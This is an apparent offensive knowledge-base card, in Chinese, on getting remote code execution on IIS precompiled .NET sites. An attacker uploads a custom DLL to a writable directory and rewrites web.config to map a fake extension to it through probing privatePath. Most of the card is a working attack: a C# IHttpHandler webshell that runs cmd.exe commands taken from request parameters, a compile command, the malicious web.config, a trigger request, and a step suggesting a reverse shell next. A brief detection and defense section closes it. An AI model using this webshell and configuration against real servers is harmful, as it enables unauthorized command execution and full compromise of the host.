---
id: web-dotnet-iis-webconfig-probing-custom-handler-nonbin-rce
title: IIS 预编译站点写 web.config 加载非 bin 目录程序集：probing privatePath 加自定义 IHttpHandler 后缀映射 RCE
type: scenario
domain: web
path: web/dotnet/iis
technique: iis-webconfig-probing-custom-handler-nonbin-rce
aliases:
- probing privatePath 加载 DLL
- 非 bin 目录程序集加载
- web.config 自定义 handler
- IHttpHandler 小马
- 预编译站点 getshell
tags:
- iis
- dotnet
- aspnet
- webconfig
- handler
- probing
- assembly-load
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V804
  verified_at: '2026-11-15T06:14:37+08:00'
  notes: 已对照原文全文与 9 张图片核对：预编译/updatable=false、web.config 不参与预编译、默认 handlers 映射（*.ashx→SimpleHandlerFactory 等）、<add path="*.xxx" type="IsapiModules.Handler,IsapiModules.Handler" preCondition="integratedMode">、<probing privatePath="Lib"/>、/anywhere.xxx?method=cmd&cmdline=whoami 均一致。原文 handler 代码调用未定义的 ExeCommand、且类未写 namespace，卡片 PoC 已改写为可用 Process 回显实现并补上 namespace IsapiModules 使 type 字符串与程序集/类型名匹配，staging 与 knowledge 同步修改。dedup_review 成立：webconfig-handler-self-execution 是 web.config 自身交 asp.dll/PageBuildProvider 解析，本卡为加载上传到非 bin 目录的自定义 DLL；bin module 卡要求写 bin。跳过项 web-dotnet-tplus-upload-aspx-precompiled-dll-bin-rce 确认存在。未验证点：未在 IIS 环境实测 handler 加载；原文未给产品/版本，affected_versions 不填；frontmatter 无 sources/source_url。
---

## 一句话结论

当 IIS 预编译 .NET 站点只允许把文件上传到固定目录（如 `/Lib/`）、但可以修改 `web.config` 时，可以把实现 `IHttpHandler` 的自定义 DLL 传到该目录，在 `web.config` 注册 `*.xxx` 到自定义 handler，并用 `<probing privatePath="Lib"/>` 让程序集加载器从该目录探测程序集；访问任意 `.xxx` URL 即由自定义 handler 执行命令——无需写 bin，也不受预编译站点拒绝动态编译 aspx 的限制。

## 原理

- **预编译站点的限制**：ASP.NET 预编译部署时所有页面/代码被编译进 `bin`，`PrecompiledApp.config` 中 `updatable="false"` 时磁盘上的 `.aspx`/`.cs` 不会被动态编译，直接上传 webshell 源码不执行；该文件的修改或删除还要重启 IIS 才生效。
- **web.config 是例外**：站点配置文件不参与预编译，可随时修改（应用池回收后生效），且它决定请求处理管线：`<system.webServer><handlers>` 按 path/verb 把请求分发给指定类型；`<runtime><assemblyBinding><probing privatePath="..."/>` 指定程序集探测目录。
- **handler 映射**：`<add name="..." path="*.xxx" verb="*" type="IsapiModules.Handler,IsapiModules.Handler" preCondition="integratedMode" resourceType="Unspecified"/>` 把任意 `.xxx` 请求交给自定义 `IHttpHandler` 类型；`type` 的第一个值是完整类型名，第二个是程序集名。
- **非 bin 程序集加载**：默认 IIS 只在 `bin` 下找程序集；`<probing privatePath="Lib"/>` 让加载器额外在应用基目录下的 `Lib` 子目录探测。攻击者把编译好的 DLL 上传到 `/Lib/`（正是上传点允许的目录），即可在不写 bin 的情况下被加载。
- **执行**：自定义 handler 的 `ProcessRequest` 读取请求参数，用 `System.Diagnostics.Process` 启动 `cmd.exe`，把输出写回响应；代码以 `w3wp.exe` 的应用池身份运行。
- **为什么成立**：web.config 可写等价于控制请求处理逻辑；自定义后缀不在 IIS 默认的 Forbidden/StaticFile 列表里，handler 类型与程序集探测路径都由攻击者指定，三者组合等于任意代码加载。修改配置不需要重新预编译站点，只需应用池回收。

## 触发条件

- 目标为 IIS + .NET 站点，存在可写的固定上传目录（如 `/Lib/`），并且能读取/修改 `web.config`（上传加配置写入、或已有的任意文件写原语）。
- 站点为预编译模式（`updatable="false"`）或禁止动态编译，直接上传 `.aspx` 得不到执行。
- 应用程序池为集成模式，`handlers`/`assemblyBinding` 配置节未被 `overrideModeDefault="Deny"` 锁定。
- 攻击者能编译与目标 .NET Framework 版本兼容的 DLL。

## 利用步骤

1. 确认预编译：上传一个测试 `.aspx` 并访问，若提示未预编译/不能请求该文件，检查 `PrecompiledApp.config` 的 `updatable` 值。
2. 确认上传目录与 `web.config` 可写；备份原始配置内容，便于清理。
3. 编写并编译 `IHttpHandler`，把 DLL 上传到可写目录（示例为 `/Lib/IsapiModules.Handler.dll`）。
4. 在站点 `web.config` 中加入 handler 映射与 `probing privatePath` 配置（见 PoC）。
5. 等待应用池回收或触发配置变更生效，访问 `/anything.xxx?method=cmd&cmdline=whoami` 验证命令回显。
6. 替换为下载执行/反弹 shell；结束后恢复 web.config 并删除上传的 DLL。

## PoC

```csharp
// IsapiModules.Handler.cs（最小可回显版本）
using System.Diagnostics;
using System.Web;

namespace IsapiModules
{
    public class Handler : IHttpHandler
    {
        public void ProcessRequest(HttpContext context)
        {
            if (context.Request["method"] == "cmd")
            {
                var psi = new ProcessStartInfo("cmd.exe", "/c " + context.Request["cmdline"]);
                psi.RedirectStandardOutput = true;
                psi.UseShellExecute = false;
                var p = Process.Start(psi);
                context.Response.Write(p.StandardOutput.ReadToEnd());
                p.WaitForExit();
            }
        }
        public bool IsReusable { get { return false; } }
    }
}
```

```cmd
csc.exe /t:library /r:System.Web.dll -out:C:\out\IsapiModules.Handler.dll C:\src\IsapiModules.Handler.cs
```

```xml
<configuration>
  <system.webServer>
    <handlers accessPolicy="Read, Script, Write">
      <add name="PageHandlerFactory ISAPI 2.0 32" path="*.xxx" verb="*"
           type="IsapiModules.Handler,IsapiModules.Handler"
           preCondition="integratedMode" resourceType="Unspecified"/>
    </handlers>
  </system.webServer>
  <runtime>
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="Lib"/>
    </assemblyBinding>
  </runtime>
</configuration>
```

```http
GET /anywhere.xxx?method=cmd&cmdline=whoami HTTP/1.1
Host: target
```

## 变体与关联

- 变体：若能写 `bin`，可直接把 DLL 放 bin 并注册 module/handler，见 IIS 托管模块后门卡与畅捷通 T+ 预编译投 bin 卡。
- 变体：同一思路可注册 `IHttpModule`、`PageBuildProvider` 或 buildProvider，让加载/编译路径指向攻击者目录；也可把 `path` 映射到已有后缀，但会影响正常请求。
- 变体：若 IIS 启用了经典 ASP，预编译 .NET 站点下直接上传 `.asp` 脚本也能执行——ASP 由 `asp.dll` 处理，与 .NET 预编译无关，是另一条独立路径（见 ASP 木马卡）。
- 关联：[[web-dotnet-iis-webconfig-handler-self-execution]]（web.config 自身解析执行）、[[web-dotnet-iis-managed-module-backdoor-bin-webconfig]]（bin 目录托管模块后门）、[[web-dotnet-tplus-upload-aspx-precompiled-dll-bin-rce]]（预编译站点投 bin 程序集）、[[web-dotnet-aspnet-webshell-compiled-assembly-evasion]]（预编译程序集形态的 webshell）。
- 边界：`handlers`/`probing` 节被锁定时失败；经典模式需调整 `preCondition`；DLL 的 .NET 版本需与目标兼容；原文给出代码与配置但未展示实际命令回显截图，confidence 标 medium。

## 检测与防御

- 防御：锁定 `web.config` 的写权限与 `handlers`/`assemblyBinding` 配置节（`overrideModeDefault="Deny"`），对 web.config 做完整性监控；上传目录禁止存放可加载程序集并限制执行。
- 防御：预编译站点不因“aspx 不执行”就放松上传防护；应用池使用最小权限账户，禁用不必要的经典 ASP。
- 检测：web.config 变更（新增 handlers、probing privatePath、custom 后缀）；上传目录出现 DLL；请求非常规后缀（`*.xxx`）且携带 cmd/cmdline 参数；`w3wp.exe` 派生 `cmd.exe` 或异常网络连接。
